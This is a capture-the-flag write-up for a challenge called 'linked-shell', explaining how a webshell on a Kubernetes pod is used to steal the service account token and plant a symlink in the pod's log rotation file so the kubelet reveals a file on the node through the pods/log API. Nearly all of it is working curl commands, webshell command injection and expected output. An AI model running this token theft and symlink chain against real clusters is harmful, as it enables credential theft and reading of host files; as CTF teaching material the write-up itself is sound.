# Writeup linked-shell

### Main idea
Symlink in node's /var/log followed by kubelet when reading pod logs

### How
Abuse webshell to plant symlink on the pod's CURRENT container log rotation
file, then read it back through the pods/log API

### Example
1. Read the SA token through the webshell, then use it against the API outside the pod
   ```
   resp=$(curl -s -X POST -d '_POST=system&____=cat%20/var/run/secrets/kubernetes.io/serviceaccount/token' https://linked-shell.lappungctf.id/)
   TOKEN=$(printf '%s' "$resp" | grep -oE 'eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' | tail -1)

   API=https://linked-shell.lappungctf.id:16443
   curl -sk -H "Authorization: Bearer $TOKEN" "$API/api/v1/namespaces/lappungctf/pods"
   ```
2. List pods and parse a pod name + uid
   ```
   pod=$(curl -sk -H "Authorization: Bearer $TOKEN" \
     "$API/api/v1/namespaces/lappungctf/pods?labelSelector=app%3Dlinked-shell" \
     | jq -r '.items[0].metadata.name')

   uid=$(curl -sk -H "Authorization: Bearer $TOKEN" \
     "$API/api/v1/namespaces/lappungctf/pods?labelSelector=app%3Dlinked-shell" \
     | jq -r '.items[0].metadata.uid')
   ```
3. Point the pod's CURRENT container log rotation file at the node's flag

   Kubelet rotates the log file on every container restart, so do not assume
   `0.log` — link whatever rotation file exists (highest number wins; on a
   fresh pod that is `0.log`):
   ```
   log=$(curl -s -X POST --data-urlencode '_POST=system' \
     --data-urlencode "____=ls /var/log/pods/lappungctf_${pod}_${uid}/php/*.log | tail -1" \
     https://linked-shell.lappungctf.id/ | grep -oE '/var/log/[^< ]+')

   curl -s -X POST --data-urlencode '_POST=system' \
     --data-urlencode "____=rm -f $log; ln -s /root/flag.txt $log; ls -l $log" \
     https://linked-shell.lappungctf.id/
   ```
4. Read the log through the API; the kubelet follows the symlink on the node
   ```
   curl -sk -H "Authorization: Bearer $TOKEN" \
     "$API/api/v1/namespaces/lappungctf/pods/$pod/log"
   ```

   The body comes back as:
   ```
   failed to get parse function: unsupported log format: "LappungCTF{...}"
   ```

### Reference
- Log symlink chain on the node:
  ```
  API pods/log
    -> kubelet reads /var/log/containers/<container-id-hash>.log
    -> /var/log/pods/lappungctf_<pod>_<uid>/php/<N>.log   (N = rotation, +1 per restart)
    -> our planted symlink -> /root/flag.txt
  ```
- The cleanup CronJob removes the planted link within 5 minutes; plant and
  read in one go (the live target also had pods restarting, which rotates N).
